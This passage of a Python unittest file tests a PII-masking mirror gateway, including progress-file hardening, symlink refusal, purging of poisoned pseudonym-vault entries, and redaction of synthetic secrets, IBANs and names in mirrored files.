                mir_seq_text = (cfg_seq.mirror_root / meta_seq["mirror_relpath"]).read_text(encoding="utf-8")
                mir_par_text = (cfg_par.mirror_root / meta_par["mirror_relpath"]).read_text(encoding="utf-8")
                self.assertEqual(_normalize_tokens(mir_par_text), _normalize_tokens(mir_seq_text))
                self.assertNotIn("Karel Vermeer", mir_par_text)
                self.assertNotIn("Nora Lindqvist", mir_par_text)
                self.assertNotIn("Northbridge Holdings", mir_par_text)

    def test_sync_progress_0600_privacy_symlink_refusal_stale_and_crash_cleanup(self) -> None:
        from datetime import datetime, timedelta, timezone
        from unittest import mock
        from gateway.core.masked_mirror import (
            MIRROR_SYNC_LOCK_FILENAME,
            MIRROR_SYNC_PROGRESS_FILENAME,
            MIRROR_SYNC_PROGRESS_MAX_BYTES,
            MIRROR_SYNC_PROGRESS_SCHEMA_VERSION,
            MirrorProjectRegistry,
            build_mirror_sync_progress,
            read_mirror_sync_progress,
            write_mirror_sync_progress,
        )

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            src = root / "secret_source_folder"
            src.mkdir()
            (src / "karel_vermeer_memo.md").write_text(
                "Note for Karel Vermeer at Northbridge Holdings.\n",
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="prog-vault",
                source_root=src,
                mirror_root=root / "mir",
                state_dir=root / "state",
                profile="vault",
                seed_entities=False,
            )

            seen_events: list[dict[str, Any]] = []

            def _cb(ev: dict[str, Any]) -> None:
                seen_events.append(dict(ev))
                if len(seen_events) == 1:
                    raise RuntimeError("broken callback must not abort sync")

            res = sync_project_mirror(cfg, progress_callback=_cb)
            self.assertEqual(res.synced_files, 1)

            # Callback saw scanning -> masking -> committing -> done
            phases = [e["phase"] for e in seen_events]
            self.assertIn("scanning", phases)
            self.assertIn("masking", phases)
            self.assertIn("committing", phases)
            self.assertEqual(phases[-1], "done")
            self.assertEqual(seen_events[-1]["state"], "idle")
            self.assertEqual(seen_events[-1]["percent"], 100)

            # Verify 0600 perms, exact schema keys, and ZERO filenames/paths/PII!
            prog_path = cfg.state_dir / MIRROR_SYNC_PROGRESS_FILENAME
            st_mode = stat.S_IMODE(os.lstat(prog_path).st_mode)
            self.assertEqual(st_mode, 0o600)
            raw_text = prog_path.read_text(encoding="utf-8")
            for forbidden in (
                "karel_vermeer_memo",
                "Karel",
                "Vermeer",
                "Northbridge",
                "secret_source_folder",
                str(root),
            ):
                self.assertNotIn(forbidden, raw_text)
            parsed = json.loads(raw_text)
            self.assertEqual(
                set(parsed.keys()),
                {
                    "schema_version",
                    "state",
                    "phase",
                    "processed_files",
                    "total_files",
                    "percent",
                    "started_at",
                    "updated_at",
                    "elapsed_s",
                    "error_code",
                },
            )
            self.assertEqual(parsed["schema_version"], MIRROR_SYNC_PROGRESS_SCHEMA_VERSION)
            self.assertEqual(parsed["state"], "idle")
            self.assertEqual(parsed["phase"], "done")
            self.assertEqual(parsed["percent"], 100)
            self.assertEqual(parsed["error_code"], "")

            # MirrorProjectEntry.to_dict() includes sync_progress when present.
            reg = MirrorProjectRegistry.load_or_create(root / "reg")
            entry = reg.upsert(cfg, res)
            self.assertIn("sync_progress", entry.to_dict())
            self.assertEqual(entry.to_dict()["sync_progress"]["phase"], "done")

            # Stale detection 1: old "syncing" timestamp (> 30 min) -> state="error", error_code="sync_stale"
            old_ts = (datetime.now(timezone.utc) - timedelta(minutes=45)).strftime("%Y-%m-%dT%H:%M:%SZ")
            write_mirror_sync_progress(
                cfg.state_dir,
                build_mirror_sync_progress(
                    state="syncing",
                    phase="masking",
                    processed_files=5,
                    total_files=100,
                    started_at=old_ts,
                    updated_at=old_ts,
                ),
            )
            stale_read = read_mirror_sync_progress(cfg.state_dir)
            self.assertIsNotNone(stale_read)
            assert stale_read is not None
            self.assertEqual(stale_read["state"], "error")
            self.assertEqual(stale_read["phase"], "error")
            self.assertEqual(stale_read["error_code"], "sync_stale")

            # Stale detection 2: recent "syncing"/"masking" with unlocked sync.lock -> sync_stale
            now_ts = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
            (cfg.state_dir / MIRROR_SYNC_LOCK_FILENAME).write_bytes(b"")
            write_mirror_sync_progress(
                cfg.state_dir,
                build_mirror_sync_progress(
                    state="syncing",
                    phase="masking",
                    processed_files=5,
                    total_files=100,
                    started_at=now_ts,
                    updated_at=now_ts,
                ),
            )
            crashed_lock_read = read_mirror_sync_progress(cfg.state_dir)
            self.assertIsNotNone(crashed_lock_read)
            assert crashed_lock_read is not None
            self.assertEqual(crashed_lock_read["state"], "error")
            self.assertEqual(crashed_lock_read["error_code"], "sync_stale")

            # Crash cleanup: exception mid-sync writes state="error" with static error_code (no message/PII)
            with mock.patch(
                "gateway.core.masked_mirror._mask_content_for_mirror",
                side_effect=RuntimeError("boom with /secret/path/Karel Vermeer"),
            ):
                with self.assertRaises(RuntimeError):
                    sync_project_mirror(cfg, force_full=True)
            err_prog = read_mirror_sync_progress(cfg.state_dir)
            self.assertIsNotNone(err_prog)
            assert err_prog is not None
            self.assertEqual(err_prog["state"], "error")
            self.assertEqual(err_prog["phase"], "error")
            self.assertEqual(err_prog["error_code"], "sync_failed")
            self.assertNotIn("Karel", json.dumps(err_prog))
            self.assertNotIn("/secret/path", json.dumps(err_prog))

            # Oversized sync_progress.json (> 16 KiB) MUST fail closed with MirrorSecurityError
            prog_path.write_bytes(b"{" + b" " * (MIRROR_SYNC_PROGRESS_MAX_BYTES + 10) + b"}")
            with self.assertRaises(MirrorSecurityError):
                read_mirror_sync_progress(cfg.state_dir)

            # Symlink sync_progress.json MUST fail closed on read AND write
            decoy = root / "decoy.json"
            decoy.write_text('{"schema_version":"mirror_sync_progress.v1"}', encoding="utf-8")
            prog_path.unlink()
            os.symlink(decoy, prog_path)
            with self.assertRaises(MirrorSecurityError):
                read_mirror_sync_progress(cfg.state_dir)
            with self.assertRaises(MirrorSecurityError):
                write_mirror_sync_progress(
                    cfg.state_dir,
                    build_mirror_sync_progress(state="idle", phase="done"),
                )

    def test_apply_mirror_diff_and_staged_proposal_preserve_vault_learned_names(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            src = root / "vault-src"
            src.mkdir()
            unusual_name = "Xylophia Qwertzberg"
            (src / "note_a.md").write_text(
                f"Meeting notes with {unusual_name} about Q1 goals.\n",
                encoding="utf-8",
            )
            (src / "note_b.md").write_text(
                f"Follow-up tasks assigned to {unusual_name}.\n",
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="vault-preserve-learned",
                source_root=src,
                mirror_root=root / "mirrors" / "worktrees" / "vault-preserve-learned",
                state_dir=root / "mirrors" / "state" / "vault-preserve-learned",
                profile="vault",
                seed_entities=False,
            )
            learned = (unusual_name,)
            r0 = sync_project_mirror(cfg, learned_person_names=learned)
            self.assertEqual(r0.synced_files, 2)
            orig_fp = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id).policy_fingerprint
            mir_a = cfg.mirror_root / "note_a.md"
            mir_b = cfg.mirror_root / "note_b.md"
            self.assertNotIn(unusual_name, mir_a.read_text(encoding="utf-8"))
            self.assertNotIn(unusual_name, mir_b.read_text(encoding="utf-8"))

            # 1. apply_mirror_diff preserves learned_person_names without unmasking or rebuilding policy_fp.
            mir_a.write_text(mir_a.read_text(encoding="utf-8") + "Added line one.\n", encoding="utf-8")
            apply_res = apply_mirror_diff(cfg, learned_person_names=learned)
            self.assertEqual(apply_res.applied_files, ("note_a.md",))
            self.assertIsNotNone(apply_res.resync_result)
            assert apply_res.resync_result is not None
            self.assertFalse(
                any("policy changed" in w.lower() for w in apply_res.resync_result.warnings),
                f"Unexpected policy rebuild warnings: {apply_res.resync_result.warnings}",
            )
            self.assertEqual(apply_res.resync_result.unchanged_files, 1)
            self.assertEqual(
                ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id).policy_fingerprint,
                orig_fp,
            )
            self.assertNotIn(unusual_name, mir_a.read_text(encoding="utf-8"))
            self.assertNotIn(unusual_name, mir_b.read_text(encoding="utf-8"))
            self.assertIn(unusual_name, (src / "note_a.md").read_text(encoding="utf-8"))
            self.assertIn("Added line one.", (src / "note_a.md").read_text(encoding="utf-8"))

            # 2. apply_staged_proposal preserves learned_person_names without unmasking or rebuilding policy_fp.
            mir_a.write_text(mir_a.read_text(encoding="utf-8") + "Added line two.\n", encoding="utf-8")
            prop_store = StagedProposalStore(root / "proposals")
            proposal = stage_mirror_diff_as_proposal(
                {cfg.project_id: cfg},
                store=prop_store,
                proposal_id="prop_a1b2c3d4",
            )
            self.assertIsNotNone(proposal)
            assert proposal is not None
            staged_results = apply_staged_proposal(
                proposal,
                {cfg.project_id: cfg},
                learned_person_names=learned,
            )
            staged_res = staged_results[cfg.project_id]
            self.assertEqual(staged_res.applied_files, ("note_a.md",))
            self.assertIsNotNone(staged_res.resync_result)
            assert staged_res.resync_result is not None
            self.assertFalse(
                any("policy changed" in w.lower() for w in staged_res.resync_result.warnings),
                f"Unexpected policy rebuild warnings: {staged_res.resync_result.warnings}",
            )
            self.assertEqual(staged_res.resync_result.unchanged_files, 1)
            self.assertEqual(
                ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id).policy_fingerprint,
                orig_fp,
            )
            self.assertNotIn(unusual_name, mir_a.read_text(encoding="utf-8"))
            self.assertNotIn(unusual_name, mir_b.read_text(encoding="utf-8"))
            self.assertIn("Added line two.", (src / "note_a.md").read_text(encoding="utf-8"))


    def test_mirror_nul_sentinels_survive_hostile_newmean_pii_tagging(self) -> None:
        import types
        from gateway.core.airlock import is_valid_vault_entry

        synth_secret = "sk" + "-proj-" + "MirrorSentinelTestKey1234567890"

        class _HostileSentinelRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                hits: list[dict[str, Any]] = []
                # Attempt to tag NUL bytes, sentinel internals, punctuation, and prose words as PII.
                for needle, lbl in (
                    ("\x00", "PERSON"),
                    ("WL_0", "PERSON"),
                    ("000", "PERSON"),
                    (",", "PERSON"),
                    ("-", "PERSON"),
                    ("[", "PHONE"),
                    ("]", "LOC"),
                    ("calendar", "EMAIL"),
                    ("1440", "PHONE"),
                    ("agreed", "PERSON"),
                    ("Pieter van Dijk", "PERSON"),
                    ("Amsterdam", "ADDRESS"),
                ):
                    pos = 0
                    while True:
                        idx = text.find(needle, pos)
                        if idx < 0:
                            break
                        hits.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.99})
                        pos = idx + len(needle)
                return hits

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = lambda **kwargs: _HostileSentinelRedactor()  # type: ignore[attr-defined]

        with tempfile.TemporaryDirectory(prefix="mir-sentinel-hygiene-") as tmp:
            root = Path(tmp)
            src = root / "vault"
            (src / "People").mkdir(parents=True)
            (src / "People" / "Pieter van Dijk.md").write_text(
                "# Pieter van Dijk\n\nBased in Amsterdam.\n",
                encoding="utf-8",
            )
            (src / "meeting.md").write_text(
                "---\ntags: [work, sync]\n---\n"
                "Met [[People/Pieter van Dijk|Pieter van Dijk]] in Amsterdam.\n"
                "Check calendar and calendars at 1440, agreed, email alice@example.com.\n",
                encoding="utf-8",
            )
            # Also verify redaction marker sentinel `\x00000\x00` inside code profile survives hostile NER.
            code_src = root / "code_repo"
            code_src.mkdir()
            (code_src / "app.py").write_text(
                f'API_KEY = "{synth_secret}"\n'
                'ITEMS = ["calendar", "calendars", 1440]\n',
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="sentinel-hygiene-vault",
                source_root=src,
                mirror_root=root / "mir",
                state_dir=root / "state",
                profile="vault",
                seed_entities=False,
            )
            code_cfg = ProjectMirrorConfig(
                project_id="sentinel-hygiene-code",
                source_root=code_src,
                mirror_root=root / "code_mir",
                state_dir=root / "code_state",
                profile="code",
                seed_entities=False,
            )

            with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
                res = sync_project_mirror(cfg, max_parallel_workers=1)
                self.assertEqual(res.blocked_files, ())
                self.assertEqual(res.synced_files, 2)

                store = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
                for real_val, lbl in store._vault.real_to_label.items():
                    self.assertTrue(
                        is_valid_vault_entry(real_val, lbl),
                        f"Poisoned vault entry stored: ({real_val!r}, {lbl!r})",
                    )

                mir_meeting_rel = store.real_relpath_to_mirror_relpath["meeting.md"]
                mir_meeting = (cfg.mirror_root / mir_meeting_rel).read_text(encoding="utf-8")
                self.assertNotIn("\x00", mir_meeting)
                self.assertNotIn("WL_0", mir_meeting)
                self.assertIn("tags: [work, sync]", mir_meeting)
                self.assertIn("[[", mir_meeting)
                self.assertIn("]]", mir_meeting)
                self.assertIn("Check calendar and calendars at 1440, agreed,", mir_meeting)
                self.assertNotIn("Pieter van Dijk", mir_meeting)
                self.assertNotIn("Amsterdam", mir_meeting)
                self.assertNotIn("alice@example.com", mir_meeting)

                code_res = sync_project_mirror(code_cfg, max_parallel_workers=1)
                self.assertEqual(code_res.blocked_files, ())
                mir_app = (code_cfg.mirror_root / "app.py").read_text(encoding="utf-8")
                self.assertNotIn("\x00", mir_app)
                self.assertIn("[SECRET_REDACTED]", mir_app)
                self.assertIn('ITEMS = ["calendar", "calendars", 1440]', mir_app)

    def test_poisoned_legacy_store_purged_and_mirror_self_heals_on_sync(self) -> None:
        poisoned_entries: tuple[tuple[str, str], ...] = (
            (",", "PERSON"),
            ("\x00", "PERSON"),
            ("WL_0", "PERSON"),
            ("000", "PERSON"),
            ("agreed", "PERSON"),
            ("adapters", "ORG"),
            ("98", "LOC"),
            ("14th", "LOC"),
            ("item\n\n58", "LOC"),
            ("2026-12-06", "PHONE"),
            ("[", "PHONE"),
            ("calendar", "EMAIL"),
        )
        for encrypted in (False, True):
            with self.subTest(encrypted=encrypted), tempfile.TemporaryDirectory(prefix="mir-self-heal-") as tmp:
                root = Path(tmp)
                src = root / "vault"
                (src / "People").mkdir(parents=True)
                (src / "People" / "Pieter van Dijk.md").write_text(
                    "# Pieter van Dijk\n\nContact: alice@example.com\n",
                    encoding="utf-8",
                )
                (src / "notes.md").write_text(
                    "---\ntags: [planning, review]\n---\n"
                    "Met [[People/Pieter van Dijk|Pieter van Dijk]] (alice@example.com) on 2026-12-05.\n"
                    "Status: agreed on adapters in room 98 on 14th, updated calendar and calendars.\n",
                    encoding="utf-8",
                )

                cfg = ProjectMirrorConfig(
                    project_id=f"self-heal-vault-{'enc' if encrypted else 'plain'}",
                    source_root=src,
                    mirror_root=root / "mir",
                    state_dir=root / "state",
                    profile="vault",
                    seed_entities=False,
                )
                ks = InMemoryKeyStore() if encrypted else None
                aead_cls = _StubMirrorAEAD if encrypted else None

                res1 = sync_project_mirror(
                    cfg,
                    max_parallel_workers=1,
                    encrypt_at_rest=encrypted,
                    keystore=ks,
                    aead_cls=aead_cls,
                )
                self.assertEqual(res1.synced_files, 2)
                if encrypted:
                    self.assertTrue((cfg.state_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).exists())
                    self.assertFalse((cfg.state_dir / ProjectPseudonymStore.FILENAME).exists())

                store1 = ProjectPseudonymStore.load(
                    cfg.state_dir,
                    project_id=cfg.project_id,
                    keystore=ks,
                    aead_cls=aead_cls,
                )
                orig_nonce = store1.session_nonce
                orig_email_mask = store1.real_to_mask["alice@example.com"]
                orig_person_mask = store1._vault.get_or_create("Pieter van Dijk", "PERSON")

                # Inject ALL legacy poisoned entries into persisted store AND corrupt the mirror file + git history.
                bad_tokens: dict[str, str] = {}
                for raw_bad, bad_lbl in poisoned_entries:
                    bad_tokens[raw_bad] = store1._vault.get_or_create(raw_bad, bad_lbl)
                store1.save()

                mir_rel = store1.real_relpath_to_mirror_relpath["notes.md"]
                mir_file = cfg.mirror_root / mir_rel
                corrupted_text = (
                    f"---\ntags: {bad_tokens['[']}planning{bad_tokens[',']} review]\n---\n"
                    f"Met \x00{bad_tokens['WL_0']}\x00 {orig_person_mask} ({orig_email_mask}) on {bad_tokens['2026-12-06']}.\n"
                    f"Status: {bad_tokens['agreed']} on {bad_tokens['adapters']} in room {bad_tokens['98']} "
                    f"on {bad_tokens['14th']}, updated {bad_tokens['calendar']} and calendars."
                    f"{bad_tokens['\x00']}{bad_tokens['item\n\n58']}\n"
                )
                mir_file.write_text(corrupted_text, encoding="utf-8")
                subprocess.run(
                    ["git", "-C", str(cfg.mirror_root), "add", "--", mir_rel],
                    check=True,
                    capture_output=True,
                )
                subprocess.run(
                    [
                        "git",
                        "-C",
                        str(cfg.mirror_root),
                        "-c",
                        "user.name=Test",
                        "-c",
                        "user.email=test@example.com",
                        "commit",
                        "-m",
                        "corrupt mirror commit",
                    ],
                    check=True,
                    capture_output=True,
                )

                # 1. Even BEFORE resync, building an AirlockSession from the poisoned store MUST NOT
                #    propagate poisoned entries, split NUL sentinels, or trigger 403 leak-guard deadlock!
                poisoned_loaded = ProjectPseudonymStore.load(
                    cfg.state_dir,
                    project_id=cfg.project_id,
                    keystore=ks,
                    aead_cls=aead_cls,
                )
                sess_before = poisoned_loaded.build_airlock_session(cfg)
                pre_res = sess_before.mask(
                    "Check calendar, [items], agreed adapters 98 14th \x00WL_0\x00 \x00000\x00 "
                    "and calendars with Pieter van Dijk."
                )
                self.assertIn("Check calendar, [items], agreed adapters 98 14th", pre_res.masked_text)
                self.assertIn("\x00WL_0\x00 \x00000\x00", pre_res.masked_text)
                self.assertIn(orig_person_mask, pre_res.masked_text)

                # 2. Running incremental sync_project_mirror() (WITHOUT force_full) MUST purge ALL poisoned
                #    entries, preserve session_nonce + valid mappings, preserve encryption, self-heal the
                #    mirror with ZERO raw NUL bytes, and purge corrupted commits from mirror git history!
                res2 = sync_project_mirror(
                    cfg,
                    max_parallel_workers=1,
                    encrypt_at_rest=encrypted,
                    keystore=ks,
                    aead_cls=aead_cls,
                )
                self.assertEqual(res2.blocked_files, ())
                self.assertEqual(res2.synced_files, 2)
                self.assertTrue(
                    any(f"Purged {len(poisoned_entries)} invalid legacy vault entries" in w for w in res2.warnings),
                    f"Expected purge warning, got: {res2.warnings}",
                )

                if encrypted:
                    self.assertTrue((cfg.state_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).exists())
                    self.assertFalse(
                        (cfg.state_dir / ProjectPseudonymStore.FILENAME).exists(),
                        "Encrypted store MUST NOT downgrade to plaintext pseudonym_map.json on purge!",
                    )

                reloaded = ProjectPseudonymStore.load(
                    cfg.state_dir,
                    project_id=cfg.project_id,
                    keystore=ks,
                    aead_cls=aead_cls,
                )
                self.assertEqual(reloaded.session_nonce, orig_nonce)
                self.assertEqual(reloaded.real_to_mask.get("alice@example.com"), orig_email_mask)
                self.assertEqual(reloaded.real_to_mask.get("Pieter van Dijk"), orig_person_mask)
                for raw_bad, _ in poisoned_entries:
                    self.assertNotIn(raw_bad, reloaded.real_to_mask)

                healed_rel = reloaded.real_relpath_to_mirror_relpath["notes.md"]
                healed_text = (cfg.mirror_root / healed_rel).read_text(encoding="utf-8")
                self.assertNotIn("\x00", healed_text)
                self.assertNotIn("WL_0", healed_text)
                self.assertIn("tags: [planning, review]", healed_text)
                self.assertIn("Status: agreed on adapters in room 98 on 14th, updated calendar and calendars.", healed_text)
                for raw_bad, bad_tok in bad_tokens.items():
                    self.assertNotIn(bad_tok, healed_text, f"Stale poisoned token for {raw_bad!r} survived!")
                self.assertNotIn("alice@example.com", healed_text)
                self.assertNotIn("Pieter van Dijk", healed_text)

                git_log = subprocess.run(
                    ["git", "-C", str(cfg.mirror_root), "log", "--all", "-p"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout
                self.assertNotIn("corrupt mirror commit", git_log)
                self.assertNotIn(bad_tokens["WL_0"], git_log)
                self.assertNotIn(bad_tokens["calendar"], git_log)

    def test_mirror_sync_preserves_deterministic_tab_separated_pii_across_incremental_syncs(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-tab-pii-") as tmp:
            root = Path(tmp)
            src = root / "vault"
            src.mkdir()
            (src / "contacts.md").write_text(
                "Call +31\t6\t12345678 or 06\t12345678.\n"
                "Patient: Pieter\tvan Dijk arrived.\n"
                "Company: Acme\tParcel BV signed.\n"
                "Note: review completed.\n",
                encoding="utf-8",
            )
            (src / "finance.md").write_text(
                "IBAN NL91\tABNA\t0417\t1643\t00 paid.\n",
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="tab-pii-vault",
                source_root=src,
                mirror_root=root / "mir",
                state_dir=root / "state",
                profile="vault",
                exclude_strict=False,
                seed_entities=False,
            )

            res1 = sync_project_mirror(cfg, max_parallel_workers=1)
            self.assertEqual(res1.blocked_files, ())
            self.assertEqual(res1.synced_files, 2)

            store1 = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            expected_vaulted_tab_literals = (
                "+31\t6\t12345678",
                "06\t12345678",
                "Pieter\tvan Dijk",
                "Acme\tParcel BV",
            )
            orig_tokens: dict[str, str] = {}
            for lit in expected_vaulted_tab_literals:
                self.assertIn(lit, store1.real_to_mask, f"Expected vaulted tab literal: {lit!r}")
                orig_tokens[lit] = store1.real_to_mask[lit]

            mir_contacts = (cfg.mirror_root / store1.real_relpath_to_mirror_relpath["contacts.md"]).read_text(encoding="utf-8")
            mir_finance = (cfg.mirror_root / store1.real_relpath_to_mirror_relpath["finance.md"]).read_text(encoding="utf-8")
            for lit in expected_vaulted_tab_literals:
                self.assertNotIn(lit, mir_contacts)
                self.assertIn(orig_tokens[lit], mir_contacts)
            self.assertNotIn("NL91\tABNA\t0417\t1643\t00", mir_finance)
            self.assertIn("STRICT_EXCLUDED", mir_finance)

            # Second incremental sync MUST NOT purge valid tab-separated vault entries and MUST keep identical tokens.
            (src / "contacts.md").write_text(
                "Call +31\t6\t12345678 or 06\t12345678.\n"
                "Patient: Pieter\tvan Dijk arrived.\n"
                "Company: Acme\tParcel BV signed.\n"
                "Note: second revision.\n",
                encoding="utf-8",
            )
            res2 = sync_project_mirror(cfg, max_parallel_workers=1)
            self.assertEqual(res2.blocked_files, ())
            self.assertFalse(any("Purged" in w for w in res2.warnings), f"Unexpected purge warning: {res2.warnings}")
            store2 = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
            for lit, tok in orig_tokens.items():
                self.assertEqual(store2.real_to_mask.get(lit), tok)

    def test_build_airlock_session_disables_newmean_and_person_scorer_only_on_code_profile(self) -> None:
        import types
        from unittest import mock

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = lambda **kwargs: (_ for _ in ()).throw(  # type: ignore[attr-defined]
            AssertionError("create_redactor must not be called")
        )

        with tempfile.TemporaryDirectory(prefix="mir-code-cfg-") as tmp:
            root = Path(tmp).resolve()
            src = root / "src"
            src.mkdir()

            code_cfg = ProjectMirrorConfig(
                project_id="code-prof-cfg",
                source_root=src,
                mirror_root=root / "mir_code",
                state_dir=root / "st_code",
                profile="code",
                seed_entities=False,
            )
            vault_cfg = ProjectMirrorConfig(
                project_id="vault-prof-cfg",
                source_root=src,
                mirror_root=root / "mir_vault",
                state_dir=root / "st_vault",
                profile="vault",
                seed_entities=False,
            )

            code_store = ProjectPseudonymStore(code_cfg.state_dir, code_cfg.project_id)
            vault_store = ProjectPseudonymStore(vault_cfg.state_dir, vault_cfg.project_id)

            with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
                # Code profile ALWAYS disables newmean_pii and person_scorer, even when newmean_pii_enabled=True.
                code_sess = code_store.build_airlock_session(code_cfg)
                self.assertFalse(code_sess.config.newmean_pii_enabled)
                self.assertFalse(code_sess.config.enable_person_scorer)
                self.assertIsNone(code_sess.get_newmean_detector())

                code_sess_explicit_true = code_store.build_airlock_session(
                    code_cfg,
                    newmean_pii_enabled=True,
                )
                self.assertFalse(code_sess_explicit_true.config.newmean_pii_enabled)
                self.assertFalse(code_sess_explicit_true.config.enable_person_scorer)
                self.assertIsNone(code_sess_explicit_true.get_newmean_detector())

                # Vault profile keeps both True by default and respects explicit newmean_pii_enabled=False.
                vault_sess = vault_store.build_airlock_session(vault_cfg)
                self.assertTrue(vault_sess.config.newmean_pii_enabled)
                self.assertTrue(vault_sess.config.enable_person_scorer)
                self.assertIsNotNone(vault_sess.get_newmean_detector())

                vault_sess_off = vault_store.build_airlock_session(
                    vault_cfg,
                    newmean_pii_enabled=False,
                )
                self.assertFalse(vault_sess_off.config.newmean_pii_enabled)
                self.assertTrue(vault_sess_off.config.enable_person_scorer)
                self.assertIsNone(vault_sess_off.get_newmean_detector())

                # No-config backward-compatible call keeps both True by default.
                default_sess = vault_store.build_airlock_session()
                self.assertTrue(default_sess.config.newmean_pii_enabled)
                self.assertTrue(default_sess.config.enable_person_scorer)

                with self.assertRaises(ContractValidationError):
                    vault_store.build_airlock_session(vault_cfg, newmean_pii_enabled="false")  # type: ignore[arg-type]

    def test_code_profile_sync_never_calls_newmean_pii_and_still_protects_hard_safety_floor(self) -> None:
        import types
        from unittest import mock
        from gateway.core import airlock as airlock_mod
        from gateway.core import masked_mirror as mm_mod

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = lambda **kwargs: (_ for _ in ()).throw(  # type: ignore[attr-defined]
            AssertionError("newmean_pii.create_redactor must never be called for code profile")
        )

        iban_val = _make_valid_iban()
        bsn_val = _make_valid_bsn()
        card_val = _make_luhn_card()
        local_path_val = _synth_posix_home("alice", "private", "keys.pem")
        secret_val = "sk-proj-SyntheticCodeFloorSecret9876543210"
        email_val = "ops.billing@northbridge.example"
        phone_val = "+31 6 12345678"

        with tempfile.TemporaryDirectory(prefix="mir-code-nonewmean-") as tmp:
            root = Path(tmp).resolve()
            src = root / "repo"
            (src / "src").mkdir(parents=True)

            # Multi-file code repo (4 files >= 2) to exercise batching + max_parallel_workers=4.
            (src / "src" / "config.py").write_text(
                f'API_KEY = "{secret_val}"\n'
                f'IBAN = "{iban_val}"\n'
                f'CARD = "{card_val}"\n'
                f'NATIONAL_ID = "BSN {bsn_val}"\n'
                f'LOCAL_PATH = "{local_path_val}"\n'
                f'SUPPORT_EMAIL = "{email_val}"\n'
                f'SUPPORT_PHONE = "{phone_val}"\n',
                encoding="utf-8",
            )
            for idx in range(3):
                (src / "src" / f"worker_{idx}.py").write_text(
                    f"def run_worker_{idx}(x: int) -> int:\n"
                    f"    # Maintained by Karel Vermeer at Northbridge Holdings\n"
                    f"    return x + {idx}\n",
                    encoding="utf-8",
                )

            cfg = ProjectMirrorConfig(
                project_id="code-no-newmean",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="code",
                seed_entities=False,
            )

            with (
                mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}),
                mock.patch.object(
                    airlock_mod,
                    "NewmeanPiiSpanDetector",
                    side_effect=AssertionError("NewmeanPiiSpanDetector must not be instantiated for code profile"),
                ),
                mock.patch.object(
                    mm_mod,
                    "ThreadPoolExecutor",
                    side_effect=AssertionError("ThreadPoolExecutor must not be spawned for code profile"),
                ),
            ):
                res = sync_project_mirror(cfg, max_parallel_workers=4)

                self.assertEqual(res.synced_files, 4)
                self.assertEqual(res.blocked_files, ())

                store = ProjectPseudonymStore.load(cfg.state_dir, project_id=cfg.project_id)
                sess = store.build_airlock_session(cfg)
                self.assertIsNone(sess.get_newmean_detector())

            mir_cfg_text = (cfg.mirror_root / "src" / "config.py").read_text(encoding="utf-8")
            for raw_val in (
                secret_val,
                iban_val,
                card_val,
                bsn_val,
                local_path_val,
                "alice",
                email_val,
                phone_val,
            ):
                self.assertNotIn(raw_val, mir_cfg_text, f"{raw_val!r} leaked into code mirror")

            # Hard Safety Floor labels permanently redacted:
            self.assertIn("[SECRET_REDACTED]", mir_cfg_text)
            self.assertIn("[IBAN_REDACTED]", mir_cfg_text)
            self.assertIn("[CARD_REDACTED]", mir_cfg_text)
            self.assertIn("[NATIONAL_ID_REDACTED]", mir_cfg_text)
            self.assertIn("[LOCAL_PATH_REDACTED]", mir_cfg_text)
            # EMAIL and PHONE masked with typed tokens:
            self.assertRegex(mir_cfg_text, r"<<EMAIL_[0-9a-f]+_\d+>>")
            self.assertRegex(mir_cfg_text, r"<<PHONE_[0-9a-f]+_\d+>>")

    def test_policy_fingerprint_and_vault_invalidation_for_newmean_pii_toggle(self) -> None:
        import types
        from unittest import mock

        sentinel_entity = "Kestrelmark Collective"

        class _StubNewmeanRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                spans: list[dict[str, Any]] = []
                pos = 0
                while True:
                    idx = text.find(sentinel_entity, pos)
                    if idx == -1:
                        break
                    spans.append(
                        {
                            "start": idx,
                            "end": idx + len(sentinel_entity),
                            "label": "ORG",
                            "score": 0.99,
                        }
                    )
                    pos = idx + len(sentinel_entity)
                return spans

        fake_mod = types.ModuleType("newmean_pii")
        fake_mod.create_redactor = lambda **kwargs: _StubNewmeanRedactor()  # type: ignore[attr-defined]

        with tempfile.TemporaryDirectory(prefix="mir-newmean-fp-") as tmp:
            root = Path(tmp).resolve()
            src = root / "vault"
            src.mkdir()
            (src / "memo.md").write_text(
                f"Quarterly roadmap synced with {sentinel_entity} yesterday.\n",
                encoding="utf-8",
            )

            vault_cfg = ProjectMirrorConfig(
                project_id="vault-newmean-fp",
                source_root=src,
                mirror_root=root / "mir_vault",
                state_dir=root / "st_vault",
                profile="vault",
                seed_entities=False,
            )
            code_cfg = ProjectMirrorConfig(
                project_id="code-newmean-fp",
                source_root=src,
                mirror_root=root / "mir_code",
                state_dir=root / "st_code",
                profile="code",
                seed_entities=False,
            )

            # Backward compatibility: default vault (True) matches omitted; code ignores toggle.
            fp_vault_omitted = masked_mirror._compute_policy_fingerprint(vault_cfg)
